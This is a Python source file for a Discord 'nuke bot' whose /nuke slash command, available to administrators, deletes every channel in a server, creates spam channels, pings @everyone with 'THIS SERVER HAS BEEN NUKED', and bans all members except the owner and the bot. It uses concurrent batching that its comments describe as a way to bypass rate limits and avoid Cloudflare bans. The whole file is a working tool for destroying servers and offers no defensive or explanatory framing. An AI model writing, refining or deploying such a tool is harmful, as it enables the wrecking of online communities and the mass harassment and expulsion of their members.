# language: Python, file: main.py
# Optimized Nuke Bot with Slash Commands and Async Concurrency

import os
import discord
from discord import app_commands
from discord.ext import commands
import asyncio

TOKEN = os.getenv("DISCORD_TOKEN")

intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

@bot.event
async def on_ready():
    print(f"[+] Logged in as {bot.user} (ID: {bot.user.id})")
    try:
        synced = await bot.tree.sync()
        print(f"[+] Synced {len(synced)} slash command(s)")
    except Exception as e:
        print(f"[-] Failed to sync commands: {e}")
    print("[+] Ready to nuke.")

# Helper function to prevent overwhelming the API all at once
async def safe_gather(tasks, limit=10):
    semaphore = asyncio.Semaphore(limit)
    async def sem_task(task):
        async with semaphore:
            try:
                return await task
            except Exception:
                return None
    return await asyncio.gather(*(sem_task(t) for t in tasks))

@bot.tree.command(name="nuke", description="Destroys the server.")
@app_commands.checks.has_permissions(administrator=True)
async def nuke(interaction: discord.Interaction):
    embed = discord.Embed(
        title="☢️ Destruction Initiated",
        description="You have triggered the nuke sequence. Executing at maximum speed...",
        color=discord.Color.blue()
    )
    embed.add_field(
        name="Status", 
        value="`[🟢]` Delete Channels\n`[🟢]` Create Spam Channels\n`[🟢]` Ping Everyone\n`[🟢]` Ban All", 
        inline=False
    )
    embed.set_footer(text="This message is only visible to you.")
    
    # 1. Send the Ephemeral message IMMEDIATELY
    await interaction.response.send_message(embed=embed, ephemeral=True)

    guild = interaction.guild
    await asyncio.sleep(0.5) # Tiny delay to ensure embed is sent

    # 2. DELETE ALL CHANNELS (Concurrent)
    delete_tasks = []
    for channel in guild.channels:
        delete_tasks.append(channel.delete())
    
    # Fire deletions in batches of 10 to bypass rate limits
    await safe_gather(delete_tasks, limit=10)

    # 3. CREATE SPAM CHANNELS (Concurrent)
    create_tasks = []
    for i in range(10):
        create_tasks.append(guild.create_text_channel(name="destroyed-by-meteor"))
    
    new_channels = await safe_gather(create_tasks, limit=5)
    new_channels = [c for c in new_channels if isinstance(c, discord.TextChannel)]

    # 4. PING EVERYONE IN NEW CHANNELS
    ping_tasks = []
    for channel in new_channels:
        ping_tasks.append(channel.send("@everyone **THIS SERVER HAS BEEN NUKED** ☢️"))
    
    await safe_gather(ping_tasks, limit=5)

    # 5. BAN EVERYONE (Concurrent)
    ban_tasks = []
    for member in guild.members:
        # Don't ban the bot itself or the server owner
        if member != guild.owner and member != bot.user:
            ban_tasks.append(member.ban(reason="Nuke"))
            
    # Banning takes a toll on API, keep limit low to avoid Cloudflare ban
    await safe_gather(ban_tasks, limit=5)

    print(f"[+] Nuke completed in {guild.name}")

@nuke.error
async def nuke_error(interaction: discord.Interaction, error: app_commands.AppCommandError):
    if isinstance(error, app_commands.MissingPermissions):
        await interaction.response.send_message("You need Administrator permissions to run this.", ephemeral=True)

if __name__ == "__main__":
    if not TOKEN:
        print("[-] ERROR: DISCORD_TOKEN environment variable is missing.")
    else:
        bot.run(TOKEN)
